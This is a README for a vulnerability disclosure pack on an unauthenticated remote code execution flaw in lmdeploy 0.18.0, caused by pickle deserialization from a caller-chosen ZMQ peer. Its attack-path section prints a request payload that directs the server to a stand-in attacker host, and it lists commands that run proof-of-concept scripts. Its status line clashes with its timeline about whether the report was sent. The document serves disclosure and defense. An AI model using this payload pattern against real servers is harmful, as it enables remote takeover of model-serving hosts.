# lmdeploy-ipc-cve — LMD-IPC-01 proof pack

CVE submission pack for an unauthenticated remote code execution finding in
[InternLM/lmdeploy](https://github.com/InternLM/lmdeploy), reproduced end to end
on the released 0.18.0 wheel. No CVE ID and no vendor confirmation exist as of
2026-12-11.

| | |
|---|---|
| Finding ID | LMD-IPC-01 |
| Product | InternLM LMDeploy 0.18.0, PyTorch backend |
| Severity | Critical, CVSS 3.1 9.8 `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| CWE | CWE-502 (deserialization of untrusted data) |
| CVE | none assigned |
| Status | Confirmed live; report not yet sent |

## Contents

- [Contents](#contents)
- [The bug, simply](#the-bug-simply)
- [Attack path](#attack-path)
- [Potential harm](#potential-harm)
- [Affected](#affected)
- [Severity](#severity)
- [What is proven](#what-is-proven)
- [Why this is not a duplicate](#why-this-is-not-a-duplicate)
- [Repo layout](#repo-layout)
- [Reproduce](#reproduce)
- [Evidence](#evidence)
- [Timeline](#timeline)
- [Disclosure status](#disclosure-status)
- [License](#license)

## The bug, simply

The server has a route that receives model weights from `checkpoint-engine`
through CUDA shared memory. The client names the network address of the
checkpoint-engine side in the JSON body.

The server connects to that address and unpickles the first message it gets.
Pickle can run code while it loads data. So any client that can reach the API
can run a command as the serving process.

The server needs no password unless the operator adds `--api-keys`.

## Attack path

```text
POST /update_weights_from_ipc   {"zmq_handles": {"GPU-<uuid>": "tcp://attacker:5555"}}
  -> management.py:118         handler; only JSON content-type is checked
  -> agent.py:1693             request value used as the ZMQ address, unchanged
  -> agent.py:1707             worker.update_weights_from_ipc(...)
  -> checkpoint_engine worker.py:59   socket.connect("tcp://attacker:5555")
  -> checkpoint_engine worker.py:63   socket.recv_pyobj() -> pickle.loads
  -> __reduce__ runs os.system in the engine process
```

`GET /update_weights_from_ipc` returns the GPU UUID that the JSON key must
match. It also needs no password.

The sleep check (`reject_reason`, `agent.py:1699-1700`) runs only inside the
weight callback, after the pickle is loaded. The engine does not need
`--empty-init`, `/sleep` or `/wakeup`. The live runs used a running server with
weights loaded.

### The readiness flag does not block the attack

`GET /update_weights_from_ipc` returns `ready=False` in the live runs. That is
correct and expected. In `management.py:91-94`:

```python
worker_statuses = await async_engine.engine.get_checkpoint_engine_status()
worker_ready = bool(worker_statuses) and all(item['ready'] for item in worker_statuses)
lifecycle_ready = async_engine.is_sleeping and 'kv_cache' in async_engine.sleeping_tags
ready = worker_ready and lifecycle_ready
```

`worker_ready` was true (checkpoint-engine 0.4.2 present). `lifecycle_ready`
was false because the server was not sleeping. That only stops the *weight
update*. The worker still connects and deserializes the first message. So the
`ready` flag describes weight-update safety, not deserialization safety.

## Potential harm

- Full remote code execution as the user that runs `api_server`.
- Default bind is `0.0.0.0:23333`. Any host that can reach the port can attack.
- No prior access, no key, and no user action is needed on a default server.
- The attacker can read or change model weights, read secrets in the process
  environment, and start other processes on the host.

## Affected

- lmdeploy 0.18.0 (the route first appears in this release) and `main` at
  commit `3ce1cb114fb24ba0c591fc8264f6d3e66c50f3f2` (verified 2026-12-11).
- The route is absent in v0.15.0, v0.16.0 and v0.17.0 (checked in tagged source).
- Conditions: `--backend pytorch`, CUDA, and the optional `checkpoint-engine`
  package installed (docs tell users to install `checkpoint-engine==0.4.2`).
- With `--api-keys` set, a valid key is needed (PR:L, score 8.8). Default
  deployments have no key.
- First affected commit: PR #4913 ("feat: support checkpoint-engine weight
  updates"), merged 2026-09-11 as `309d2b5`; first release 0.18.0.
- Dependency side: `checkpoint-engine` is not in lmdeploy's requirements. The
  docs pin 0.4.2, the latest stable release (PyPI, 2026-07-04). Versions 0.4.0,
  0.4.1, 0.4.2 and the 0.4.3rc0 pre-release all contain `recv_pyobj()`
  (checked in the released wheels).

## Severity

`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = 9.8.

The score assumes the IPC feature is in use, as its documentation describes.
Deployments without `checkpoint-engine` installed are not exposed (the import
fails before the socket connect).

## What is proven

Test on 2026-12-11, this machine (RTX 4060 Laptop, 8 GB):

- Real `lmdeploy serve api_server .model --backend pytorch` from the 0.18.0
  wheel. Model loaded, warmup done, `/health` = healthy.
- Real `GET` returned the GPU UUID with no key.
- Real `POST` made the engine worker connect to the attacker's ZMQ socket and
  unpickle the payload.
- Marker file written inside the server's engine process:
  `pid=144563 uid=1000`, and `ps` shows its parent is the `api_server` PID
  `144506`.
- Server log shows the exact frames: `agent.py:1707` and
  `checkpoint_engine/worker.py:63` (the traceback stops at the `assert` on
  line 64, after the pickle already ran).

Remote test, two containers on a private docker bridge (separate network
namespaces, no loopback):

- Target `172.19.0.2`, attacker `172.19.0.3`; the attacker reached the API by
  container name, and the target connected back to `tcp://172.19.0.3:5557`.
- Target log shows `172.19.0.3` on both requests.
- Marker inside the target: `pid=829`, parent PID `1` (the API server),
  cmdline `multiprocessing.spawn` — the engine worker.
- Full log: `evidence/remote-run.log`. Script: `pocs/attack-remote.sh`.
  `uid=0` there is the container user; the host user is not root.

Not proven: behaviour of other model families and of the Ray executor. The code
path is the same, but only the default multi-process executor was tested.

## Why this is not a duplicate

| Public ID | Sink | Covered here? |
|---|---|---|
| CVE-2026-119706 | `/update_weights` + `serialized_named_tensors` + `ForkingPickler.loads` | No: other route, other sink, HTTP body only |
| CVE-2025-66455 | `/distserve/p2p_connect` -> `handle_zmq_recv` | No: other feature, fixed in 0.16.0 |
| CVE-2025-59953 | ZMQ RPC `call_and_response` | No |
| CVE-2026-76850 | `handle_zmq_recv` | No |

The repo advisory list (8 GHSA entries) and OSV (19 records) hold no entry for
this route. GitHub issue and PR search for `zmq_handles` returns only unrelated
work on weight versions (PR #5260).

PR #4964 ("Reject pickle on HTTP /update_weights", open, unmerged) says this
route "does not pickle HTTP bodies". That is true for the body. It misses the
pickle in the ZMQ stream that the same request selects.

This matters for the fix strategy. The PR's docs point users to
`/update_weights_from_distributed` and `/update_weights_from_ipc` as the safe
way to send weights. The second path is the one in this report. A user who
follows that guidance moves from one unsafe deserialization path to another,
and the new one is open by default. Closing `/update_weights` alone leaves this
route reachable.

### Three controls, only one of them present

1. HTTP authentication: off unless `--api-keys` is set.
2. Authorization for an admin weight update: none; any key holder may call it.
3. Trust in the ZMQ peer: the caller names the peer, and the server unpickles
   from it. This is the design mistake.

Control 3 fails even when 1 and 2 pass. A valid key holder can still choose the
peer. The endpoint must come from server configuration, and the wire format
must not be able to run code.

### CVE-2026-76850 does not fix this path

CVE-2026-76850 is the closest match: `/distserve/p2p_connect` also sends a
caller-chosen ZMQ address to `recv_pyobj()`. Its fix, commit `f05b4ad8`
(2026-08-12, PR #4812), changes **one file**: `disagg/conn/engine_conn.py`.
It replaces pickle with JSON on that P2P link. In 0.18.0 the fixed file says so
in a comment (lines 76-85), and `grep -r recv_pyobj lmdeploy/pytorch/disagg`
returns no live call.

The new route does not use `engine_conn.py`. It calls into
`checkpoint-engine`, a separate package, with its own receiver. Fixing the
distserve link did not and cannot change that code. The IPC feature was added
one month later, after the fix, so it is a new instance of the same pattern in
new code, not a regression of the old one.

## Repo layout

| Path | Contents |
|---|---|
| `pocs/` | setup, run, attack, remote target and attacker scripts, model build |
| `cve-submission/` | paste-ready advisory, attack narrative, manifest, range notes, attacker cost |
| `evidence/` | live run log, marker, environment, source excerpts, SHA256SUMS |
| `advisory.json` | machine-readable facts |
| `AGENTS.md` | guide for agents |
| `PRIORITY.md` | authorship and first-disclosure record |

## Reproduce

Needs Linux, an NVIDIA GPU with about 4 GB free, Python 3.10–3.12, internet.

```bash
pocs/setup.sh     # one time: venv, pinned packages, tiny model (~2.5 GB)
pocs/run.sh       # start real server, exploit, check PID, stop
```

Separate-host test (two containers, separate network namespaces):

```bash
docker network create lmdnet
VENV=/path/to/venv MODEL_DIR=/path/to/model pocs/target-container.sh
LMD_MARKER=/tmp/lmd_docker_pwned pocs/attack-remote.sh http://lmdtarget:23334
docker exec lmdtarget cat /tmp/lmd_docker_pwned
```

The target script passes the local GPU into the container, so it needs an NVIDIA
host and the venv with lmdeploy. Network name, container names, model dir and
port are environment variables. The marker is written inside the target
container.

`pocs/run.sh` exits 0 only when the marker PID is the API server or its engine
child. It stops the server on exit. See `evidence/live-run.log` for real output.

Use another port or an existing venv:

```bash
VENV=/path/to/venv MODEL_DIR=/path/to/model PORT=23335 pocs/run.sh
```

Manual steps are in `cve-submission/advisory.md`.

## Evidence

| File | Contents |
|---|---|
| `evidence/live-run.log` | full `pocs/run.sh` output, exit 0 |
| `evidence/live-run-marker.txt` | marker written by the server process |
| `evidence/server-trace.txt` | server-side frames and HTTP status |
| `evidence/source_snippets.txt` | 0.18.0 code with line numbers |
| `evidence/environment.txt` | OS, GPU, versions, wheel hash |
| `evidence/remote-run.log` | two-container run, attacker and target IPs, marker, PID check |
| `evidence/dependency-check.txt` | checkpoint-engine 0.4.x wheel hashes, `recv_pyobj` lines, API compatibility |
| `evidence/SHA256SUMS.txt` | checksums, verify with `sha256sum -c` |

## Timeline

| Date | Event |
|---|---|
| 2026-09-11 | Upstream PR #4913 ("feat: support checkpoint-engine weight updates") merged as `309d2b5`; first release containing the route: 0.18.0 |
| 2026-12-11 | Finding confirmed live on lmdeploy 0.18.0 + checkpoint-engine 0.4.2, local and two-container remote runs |
| 2026-12-11 | Evidence pack reviewed and corrected through iterations v2–v5 (stale PIDs removed, clean remote capture, remediation strengthened, `main` pinned to `3ce1cb1`) |
| 2026-12-11 | Repository published |
| 2026-12-11 | Submitted to VulnCheck for CVE assignment and coordinated disclosure (case `7777bc2c-5ec1-4f0f-a8f2-89a289237b32`) |

## Disclosure status

- 2026-12-11: finding confirmed live. No CVE, no GHSA.
- 2026-12-11: submitted to VulnCheck (case `7777bc2c-5ec1-4f0f-a8f2-89a289237b32`);
  VulnCheck will coordinate vendor disclosure and CVE assignment.
- This repository is the report of record for the InternLM maintainers.

## License

MIT. See `LICENSE`.
